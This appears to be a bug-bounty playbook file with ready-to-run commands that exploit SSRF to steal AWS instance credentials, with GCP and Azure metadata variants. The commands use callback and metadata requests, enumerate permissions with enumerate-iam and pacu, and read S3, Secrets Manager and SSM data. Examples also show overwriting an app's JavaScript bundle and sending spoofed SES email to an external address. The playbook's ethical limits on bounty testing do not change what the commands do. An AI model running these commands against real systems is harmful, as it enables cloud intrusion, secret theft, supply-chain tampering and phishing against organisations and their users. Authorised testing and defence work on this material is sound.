# Playbook: SSRF → AWS IAM Credential → RCE / S3 Read / Account Takeover

> The most-paid chain in cloud-hosted apps. Master this, take home critical bounties.

## When to use

- Found an SSRF (any kind)
- App is hosted on AWS (Cloudfront, ELB headers, etc.)
- IAM role likely attached to web instance

## Skills chained

```
ssrf ── (extract creds) ── cloud-misconfig ──┐
                                              ▼
                            Enumerate IAM → S3 / RDS / Lambda / SES
                                              │
                                              ▼
                        triage-validation → hackerone-reporting
```

## Step-by-step

### 1. Confirm SSRF works (`[[ssrf]]`)

```bash
# Set up listener
INTERACT=$(interactsh-client -v 2>&1 | grep -oE '[a-z0-9]{32}\.oast\.fun' | head -1)

# Send via the vulnerable endpoint
curl -X POST https://target.com/api/import \
    -H "Cookie: session=USER" \
    -H "Content-Type: application/json" \
    -d "{\"url\":\"http://${INTERACT}/\"}"

# Wait, check interactsh — see hit confirming SSRF
```

### 2. Determine cloud provider

```bash
# Headers from target
curl -sI https://target.com | grep -iE 'server|x-amz|x-azure|x-goog|cf-'

# DNS clues
dig +short target.com
# Cloudfront, ELB, GCP App Engine, Azure FrontDoor...
```

Most BB targets on AWS will use:
- EC2 + ELB
- ECS / Fargate
- Lambda (limited IMDS access)

### 3. Hit IMDSv1 (the easy path)

```bash
# Step 3a: list IAM roles attached to the instance
curl -X POST https://target.com/api/import \
    -H "Cookie: session=USER" \
    -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'

# Response: "web-prod-role"  (the role name)

# Step 3b: get the credentials
curl -X POST https://target.com/api/import \
    -H "Cookie: session=USER" \
    -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/web-prod-role"}'

# Response:
# {
#   "Code": "Success",
#   "Type": "AWS-HMAC",
#   "AccessKeyId": "ASIA...",
#   "SecretAccessKey": "...",
#   "Token": "...",
#   "Expiration": "2026-06-02T..."
# }
```

### 4. If IMDSv2 (modern default)

IMDSv2 requires a `PUT` to `/latest/api/token` first to get a session token, then `GET` with that token. **Many SSRFs only allow GET** → IMDSv2 blocks them.

Bypasses:
- Some SSRFs let you set custom HTTP method
- Some let you set custom headers (`X-aws-ec2-metadata-token-ttl-seconds: 21600`)
- Some apps proxy the request and add headers themselves

If IMDSv2 enforced and no PUT → pivot to other targets:
- Lambda execution role (different mechanism)
- ECS task role: `http://169.254.170.2/v2/credentials/<UUID>`
  - The UUID is in `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`
  - Try common: `http://169.254.170.2/v2/credentials/`
- Application's own AWS SDK config files (if file:// works)

### 5. Use the credentials

```bash
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

# Verify identity
aws sts get-caller-identity
# {
#   "UserId": "AROA...",
#   "Account": "123456789012",
#   "Arn": "arn:aws:sts::123456789012:assumed-role/web-prod-role/i-..."
# }
```

### 6. Enumerate permissions

```bash
# enumerate-iam
git clone https://github.com/andresriancho/enumerate-iam
pip install -r requirements.txt
python3 enumerate-iam.py --access-key $AWS_ACCESS_KEY_ID --secret-key $AWS_SECRET_ACCESS_KEY --session-token $AWS_SESSION_TOKEN --region us-east-1

# Output enumerates which AWS calls succeed
# (e.g., s3:ListAllMyBuckets, rds:DescribeDBInstances, iam:ListUsers)
```

```bash
# pacu (more aggressive)
pacu
> set_keys
> import_keys
> run iam__enum_users_roles_policies
> run iam__enum_permissions
> run aws__enum_account
> run s3__enum
> run rds__enum
> run lambda__enum
> run secrets__enum
```

### 7. Pivot to high-impact actions

#### S3 read (data exfil)
```bash
aws s3 ls
aws s3 ls s3://target-uploads/
aws s3 cp s3://target-uploads/sample.jpg /tmp/

# If `user-uploads` contains IDs, passport scans, etc. → CRITICAL data class
# Don't download more than needed for PoC. One file is enough.
```

#### S3 write (defacement / supply chain)
```bash
# If write permission on app-assets bucket → can replace JS!
aws s3 cp malicious.js s3://target-app-assets/main.bundle.js
# (DO NOT actually replace — note as theoretical in PoC)
```

#### Lambda function code disclosure
```bash
aws lambda list-functions
aws lambda get-function --function-name target-secret-handler
# Returns S3 URL of the function code zip → download → review for secrets
```

#### Secrets Manager / SSM Parameter Store
```bash
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id db-prod-password

aws ssm describe-parameters
aws ssm get-parameter --name "/prod/stripe/secret" --with-decryption
```

#### RDS info (then chain to network attack)
```bash
aws rds describe-db-instances
# Reveals hostnames, ports, security groups
# If app has SSRF to internal IPs, can pivot to RDS
```

#### IAM user creation (privilege escalation)
```bash
# If role has iam:CreateUser, iam:CreateAccessKey → persistence
# DO NOT actually create — note as theoretical capability
aws iam list-users
aws iam get-user-policy --user-name web-app --policy-name policy
```

#### SES email send (spoofing / phishing)
```bash
aws ses send-email --from "ceo@target.com" --to "attacker@external.com" --subject "test"
# If allowed → attacker can send as target's verified senders
```

### 8. Severity decisions

| Pivot achieved | Impact |
|---|---|
| Read role name only | Low |
| Got STS token, sts:GetCallerIdentity works | Medium |
| Can list S3 buckets | Medium-High |
| Can read sensitive S3 objects | Critical |
| Can read Secrets Manager / SSM | Critical |
| Can write to S3 app-assets | Critical (supply chain) |
| Can invoke Lambda / RDS modifications | Critical |
| Can create IAM users (persistence) | Critical+ |

### 9. Report (using `[[hackerone-reporting]]` template)

See sample in `[[ssrf]]` SKILL.md → exhibit "Critical: SSRF in /api/v3/import/url leading to AWS IAM credential disclosure".

Key elements:
- Show the SSRF + show the IMDS response + show STS verification
- Enumerate what the role can do (use `enumerate-iam`)
- Show 1 high-impact pivot (e.g., S3 sensitive read of ONE file)
- Don't pivot further (avoid harm)
- Recommend IMDSv2 + least-privilege IAM + URL whitelist

## Ethical reminders

This chain accesses CLOUD INFRASTRUCTURE belonging to the target. Strictly:

- **One sample download per pivot.** Don't enumerate everything.
- **No IAM manipulation.** Don't actually create users / change policies. Note theoretical.
- **Don't write to S3.** Even canaries can be problematic. Show capability with HeadObject only.
- **Don't probe RDS / EC2 directly.** Note the network reachability theoretical.
- **Don't use creds for anything not directly in PoC.** They're not "your" creds.
- **Save creds in encrypted format if you must.** Delete on report acceptance.

Cloud SSRF reports can land in legal gray zones — keep your blast radius tiny and well-documented.

## Other cloud providers

### GCP

```bash
# Metadata endpoint
?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Requires header: Metadata-Flavor: Google
# Some SSRFs allow header injection → otherwise blocked
```

### Azure

```bash
?url=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/

# Requires header: Metadata: true
```

Both are similar in pattern to AWS — chain SSRF → metadata → cloud API calls.

## Skills used

- `[[ssrf]]` — primary detection + escalation
- `[[cloud-misconfig]]` — IAM analysis + cloud-specific pivots
- `[[triage-validation]]` — before submitting (high-stakes report)
- `[[hackerone-reporting]]` or `[[bugcrowd-reporting]]` — the report

## Bounty expectation

This chain when fully working = $5,000–$50,000 depending on:
- Severity of exposed data
- Quality of report
- Program's max bounty
- Strategic impact (which functions of the business depend on the AWS role)

The single highest-paid BB report types are SSRF→cloud chains. Master this.
